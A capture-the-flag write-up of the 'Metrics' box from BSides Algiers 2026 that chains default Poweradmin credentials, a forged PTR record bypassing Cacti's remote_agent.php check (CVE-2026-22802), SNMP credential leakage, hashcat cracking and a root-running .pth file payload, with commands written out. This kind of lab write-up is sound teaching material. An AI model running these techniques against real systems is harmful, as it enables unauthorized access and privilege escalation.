---
description: "A Hard Linux box where default Poweradmin credentials hand over the reverse DNS zone, and a PTR record pointing at a Cacti poller name bypasses remote_agent.php authorization (CVE-2026-22802). Cacti then walks its own SNMP agent and leaks a reused password, and a .pth file in a group-writable dist-packages turns a sudo Python script into root."
tags: ["python-library-hijack", "cacti", "CVE", "linux"]
title: "BSides-2k26: Metrics"
date: 2026-12-17
draft: false
---

![The challenge card on the CTF platform](/images/writeups/bsides-algiers-2026-metrics/challenge-card.png)
*1000 points, rated Hard.*

Metrics was one of the four machines at BSides Algiers this year. The CTF had a
no-AI rule, so it was just me and a search engine, and a search engine only
matches the words you type. You need a rough idea of what you're looking for
before it helps, and figuring that out on my own was a big part of this box.
Hard, but fun.

Short version: default creds on a DNS panel let me edit reverse DNS, Cacti
trusts reverse DNS to decide who its pollers are, and as a poller I can make
Cacti walk its own SNMP, which leaks a password. Then password reuse up to
romeo, and root through a writable Python packages folder. Target is
`10.10.20.30`.

![The full attack chain](/images/writeups/bsides-algiers-2026-metrics/chain.png)

## Recon

Three open TCP ports:

```text
…/machines/metric 10.8.0.6 ❯ nmap -Pn -sT -p- --min-rate 1500 -sV -sC 10.10.20.30
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
53/tcp open  domain  PowerDNS Authoritative Server 4.8.3
80/tcp open  http    Apache httpd 2.4.58
```

An authoritative PowerDNS means this box answers DNS for a domain. Not
something you see every day, so I kept it in mind.

### More than one website

`metrics.htb` is a company page for metricscorp. The only useful part was the
team section:

![The metricscorp team page](/images/writeups/bsides-algiers-2026-metrics/metrics-team.png)
*Three names, and the emails hint that usernames are just first names.*

Directory fuzzing gave nothing but asset folders:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
img                     [Status: 301, Size: 308, Words: 20, Lines: 10]
javascript              [Status: 301, Size: 315, Words: 20, Lines: 10]
css                     [Status: 301, Size: 308, Words: 20, Lines: 10]
server-status           [Status: 403, Size: 276, Words: 20, Lines: 10]
```

So I fuzzed vhosts instead:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://10.10.20.30/ -H "Host: FUZZ.metrics.htb" \
     -w ~/tools/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -fw 20
dns                     [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 249ms]
:: Progress: [5000/5000] :: Job [1/1] :: 405 req/sec :: Duration: [0:00:20] :: Errors: 0 ::
```

> `-fw 20` filters out Apache's default page (20 words), which is what you get
> for any unknown `Host`.

## Getting into the DNS panel

`dns.metrics.htb` is Poweradmin, a web UI for PowerDNS. The directory layout
matches its source:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://dns.metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
templates               [Status: 301, Size: 322, Words: 20, Lines: 10]
lib                     [Status: 301, Size: 316, Words: 20, Lines: 10]
inc                     [Status: 301, Size: 316, Words: 20, Lines: 10]
[...]
vendor                  [Status: 301, Size: 319, Words: 20, Lines: 10]
LICENSE                 [Status: 200, Size: 32473, Words: 5350, Lines: 623]
```

No creds though.

### Down the SNMP rabbit hole

The box runs its own DNS, so maybe other infra services too. UDP scan:

```text
…/machines/metric 10.8.0.6 ❯ sudo nmap -sU -T4 10.10.20.30
PORT      STATE         SERVICE
53/udp    open          domain
161/udp   open          snmp
| snmp-info:
|   enterprise: net-snmp
|   engineIDFormat: unknown
|   engineIDData: 90c784434e5ce56900000000
|   snmpEngineBoots: 7
|_  snmpEngineTime: 11h05m00s
```

The engine ID and boot counters come from SNMPv3 discovery, so the agent speaks
v3. That means user accounts instead of community strings, and an agent that
tells you if a username exists. I tried community strings and the names from the
website anyway:

```text
…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/common.txt
Scanning 1 hosts, 4755 communities

…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/SecLists/Discovery/SNMP/snmp-onesixtyone.txt
Scanning 1 hosts, 3218 communities

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u admin 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u marcus 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u romeo 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u christina 10.10.20.30
snmpwalk: Unknown user name
```

![The "this is fine" dog sitting in a burning room](/images/writeups/bsides-algiers-2026-metrics/this-is-fine.gif)
*Me, somewhere around the fourth unknown user name.*

I got nowhere here for a good while. Then the challenge author told me the way
forward was simpler than I thought, and I realised I never tried default creds
on Poweradmin. It was `admin:admin`.

### Inside Poweradmin

Two zones:

![Poweradmin zone list](/images/writeups/bsides-algiers-2026-metrics/poweradmin-zones.png)
*A reverse zone and the forward `metrics.htb` zone.*

Searching for `_` (a SQL `LIKE` wildcard) lists every record:

![Every record in both zones](/images/writeups/bsides-algiers-2026-metrics/poweradmin-records.png)
*`metrics-cacti` and `hq-poller` were not in my subdomain wordlist.*

The reverse zone, `10.in-addr.arpa`, maps IPs back to names:

![The 10.in-addr.arpa reverse zone](/images/writeups/bsides-algiers-2026-metrics/reverse-zone.png)
*`30.20.10.10.in-addr.arpa` is `10.10.20.30` backwards, pointing at `hq-poller.metrics.htb`.*

It covers all of `10.x.x.x`, my VPN IP included, and I can add records. So I
decide what my IP reverse-resolves to. No use for it yet.

## Becoming a Cacti poller

### CVEs that went nowhere

`metrics-cacti.metrics.htb` is Cacti, version in the footer:

![Cacti 1.2.30 login](/images/writeups/bsides-algiers-2026-metrics/cacti-login.png)
*Cacti 1.2.30.*

I went through recent Cacti CVEs: CVE-2026-40079 (command injection in
`escape_command()`), the [Cacti-4HTTP2ROOT](https://github.com/tc4dy/Cacti-4HTTP2ROOT-PoC-Exploit)
PoC and a few variants of it, plus an LFI and another SQLi. None worked.

Then I found [this writeup on CVE-2026-22802](https://www.pwntricks.com/Cacti-Authentication-Bypass-0Day-CVE-2026-22802),
an auth bypass in Cacti 1.2.x, and the DNS panel and the extra poller suddenly
made sense.

### The bug

Cacti can have extra **pollers** that report back through `remote_agent.php`.
To check the caller is a poller, Cacti reverse-resolves the caller's IP and
compares the name to its poller list. And I control reverse DNS for my IP. The
check only applies when there's more than one poller, which `hq-poller` hinted
at.

Before any setup:

```text
…/machines/metric 10.8.0.6 ❯ curl http://metrics-cacti.metrics.htb/remote_agent.php
FATAL: Client authorization failed. You are not authorized to use this service
```

### Making my IP a poller

My VPN IP was `10.8.0.6`, so I added `6.0.8.10.in-addr.arpa` pointing at
`hq-poller.metrics.htb`:

![PTR record pointing my IP at hq-poller](/images/writeups/bsides-algiers-2026-metrics/ptr-hq-poller.png)
*My IP, backwards, now resolves to `hq-poller.metrics.htb`.*

```text
…/machines/metric 10.8.0.6 ❯ dig -x 10.8.0.6 @10.10.20.30 +short
hq-poller.metrics.htb.

…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=polldata&[...]'
[{"value":"114","rrd_name":"proc","local_data_id":"1"}]
```

Cacti thinks I'm `hq-poller` now.

## Back to SNMP, through Cacti

Pollers get `polldata`, `runquery`, `ping`, `snmpget`, `snmpwalk`,
`graph_json` and `discover`. `snmpwalk` is the good one: I couldn't read the
SNMP agent, but Cacti monitors it, so it already has access.

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.2.1.1'
{".1.3.6.1.2.1.1.1.0":"Linux metrics 6.8.0-110-generic #110-Ubuntu SMP PREEMPT_DYNAMIC [...] x86_64",
 ".1.3.6.1.2.1.1.4.0":"Me me@example.org",
 ".1.3.6.1.2.1.1.5.0":"metrics",
 ".1.3.6.1.2.1.1.6.0":"Sitting on the Dock of the Bay",
 [...]}
```

Rather than dump everything, I looked at the less common OIDs. The
[SNMP RCE page on HackTricks](https://hacktricks.wiki/en/network-services-pentesting/pentesting-snmp/snmp-rce.html)
pointed me at the NET-SNMP **extend** table, where an admin can attach a
script to an OID:

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.4.1.8072.1.3.2'
{[...]
 ".1.3.6.1.4.1.8072.1.3.2.2.1.2.10.97.112.112.95.104.101.97.108.116.104":"/opt/monitoring/scripts/app_health_check.sh",
 [...]
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.2":"=== Metrics Health Report ===",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.3":"MySQL: OK for user: cacti, pass: Th3_M0n1t0r_Guy#2024",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.4":"Apache: OK",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.5":"PowerDNS: OK",
 [...]}
```

The `app_health` extend (the number run is the name in ASCII) prints the MySQL
creds it checks with: `cacti` / `Th3_M0n1t0r_Guy#2024`.

## Shell as marcus

MySQL isn't exposed, so I tried the password on SSH. Nothing as-is, so I played
with it (other years, other users) until dropping the hashtag worked for marcus:
`Th3_M0n1t0r_Guy2024`.

```text
…/machines/metric 10.8.0.6 ❯ ssh marcus@10.10.20.30

marcus@metrics:~$ id
uid=1000(marcus) gid=1000(marcus) groups=1000(marcus)

marcus@metrics:~$ cat user.txt
shellmates{**************}
```

## Shell as romeo

No sudo, linpeas found nothing, but romeo has a home folder:

```text
marcus@metrics:~$ ls -la /home
drwxr-x---  4 admin  admin  4096 Dec 18 07:33 admin
drwxr-x---  4 marcus marcus 4096 Dec 18 07:41 marcus
drwxr-x---  3 romeo  romeo  4096 Dec 18 07:41 romeo
```

MySQL listens on localhost only:

```text
marcus@metrics:~$ ss -tulnp
Netid  State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
udp    UNCONN  0       0             0.0.0.0:53          0.0.0.0:*
udp    UNCONN  0       0             0.0.0.0:161         0.0.0.0:*
tcp    LISTEN  0       151         127.0.0.1:3306        0.0.0.0:*
tcp    LISTEN  0       128           0.0.0.0:53          0.0.0.0:*
tcp    LISTEN  0       4096          0.0.0.0:22          0.0.0.0:*
tcp    LISTEN  0       70          127.0.0.1:33060       0.0.0.0:*
tcp    LISTEN  0       511                 *:80                *:*
```

Here the SNMP password works with the hashtag:

```text
marcus@metrics:~$ mysql -u cacti -h localhost -p
Enter password: Th3_M0n1t0r_Guy#2024
Server version: 8.0.45-0ubuntu0.24.04.1 (Ubuntu)
```

romeo has a Cacti account:

```text
mysql> SELECT username, password FROM cacti.user_auth;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$HJ3zFIN6s4jRaePMWXiNAOy/Q9Kfa4lCb.rr9yyI7AX.SVesvJqui |
| guest    | 43e9a4ab75570f5b                                             |
| romeo    | $2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu |
+----------+--------------------------------------------------------------+
```

bcrypt, mode 3200, rockyou:

```text
…/machines/metric 10.8.0.6 ❯ hashcat -m 3200 romeo.hash ~/tools/wordlists/rockyou.txt
$2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu:moneymaker
```

Same password for his system account:

```text
romeo@metrics:~$ id
uid=1001(romeo) gid=1002(romeo) groups=1002(romeo),1001(devs)

romeo@metrics:~$ sudo -l
User romeo may run the following commands on metrics:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

Keep the `devs` group in mind.

## Shell as root

The script:

```text
romeo@metrics:~$ cat /opt/monitoring/scripts/get_stats.py
#!/usr/bin/env python3
import psutil
import os
import sys

def check_privileges():
    if os.geteuid() != 0:
        print("[-] Error: Advanced diagnostics require root privileges.")
        [...]

def memory_info():
    print("="*40, "Memory Information", "="*40)
    svmem = psutil.virtual_memory()
    print(f"Total: {svmem.total / (1024**3):.2f} GB")
    [...]

def cpu_info():
    [...]

def disk_info():
    [...]
```

No input at all, it just prints stats. But it imports `psutil`, so if I control
which `psutil` gets loaded, I run code as root. I followed this
[article on Python library hijacking](https://medium.com/@betigetin/linux-privilege-escalation-python-library-hijacking-f5030d50ddcd):
write to the module, to an earlier `sys.path` entry, or pass `PYTHONPATH`.

```text
romeo@metrics:~$ python3 -c 'import psutil; print(psutil.__file__)'
/usr/lib/python3/dist-packages/psutil/__init__.py

romeo@metrics:~$ ls -la /usr/lib/python3/dist-packages/psutil/__init__.py
-rw-r--r-- 1 root root 89169 Apr  8  2024 /usr/lib/python3/dist-packages/psutil/__init__.py
```

Not writable. The search path:

```text
romeo@metrics:~$ python3 -c 'import sys; print("\n".join(sys.path))'

/usr/lib/python312.zip
/usr/lib/python3.12
/usr/lib/python3.12/lib-dynload
/usr/local/lib/python3.12/dist-packages
/usr/lib/python3/dist-packages
```

Checking each one, `dist-packages` stood out:

```text
romeo@metrics:~$ ls -ld /usr/lib/python3/dist-packages
drwxrwxr-t 167 root devs 12288 Dec 18 07:41 /usr/lib/python3/dist-packages
```

`devs` can write to it. But it's the same folder psutil is in and it's last in
the list, so no earlier spot for a fake `psutil`. The script folder is root's,
and sudo has `env_reset` with no `SETENV`, so no `PYTHONPATH`. None of the
article's methods fit.

The `t` is the sticky bit, like `/tmp`: I can add files but not replace root's.
So I needed something Python runs just because a file exists in that folder.
That's `.pth` files.

> From this [article on `.pth` persistence](https://medium.com/@dfirloading/persistence-through-python-pth-files-695a9a34bba2):
> any line starting with `import` in a `.pth` file is executed when the
> interpreter starts, before the script.

There are already two on the box, so the folder is read at startup:

```text
romeo@metrics:~$ ls /usr/lib/python3/dist-packages/*.pth
/usr/lib/python3/dist-packages/distutils-precedence.pth
/usr/lib/python3/dist-packages/zope.interface-6.1-nspkg.pth
```

Adding my own, then running the sudo script:

```bash
echo 'import os; os.system("id > /tmp/rid; cat /root/root.txt > /tmp/flag; chmod 777 /tmp/rid /tmp/flag")' \
  > /usr/lib/python3/dist-packages/pwn.pth
sudo /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

The script prints its stats like normal, and my line already ran as root:

```text
romeo@metrics:~$ cat /tmp/rid
uid=0(root) gid=0(root) groups=0(root)

romeo@metrics:~$ cat /tmp/flag
shellmates{**************}
```

## Final thoughts

What I liked about Metrics is that every piece was part of one exploit. The DNS
panel, the SNMP agent I couldn't touch, the extra poller: I poked at them
separately for a while, and once I found the right CVE they all clicked at once.
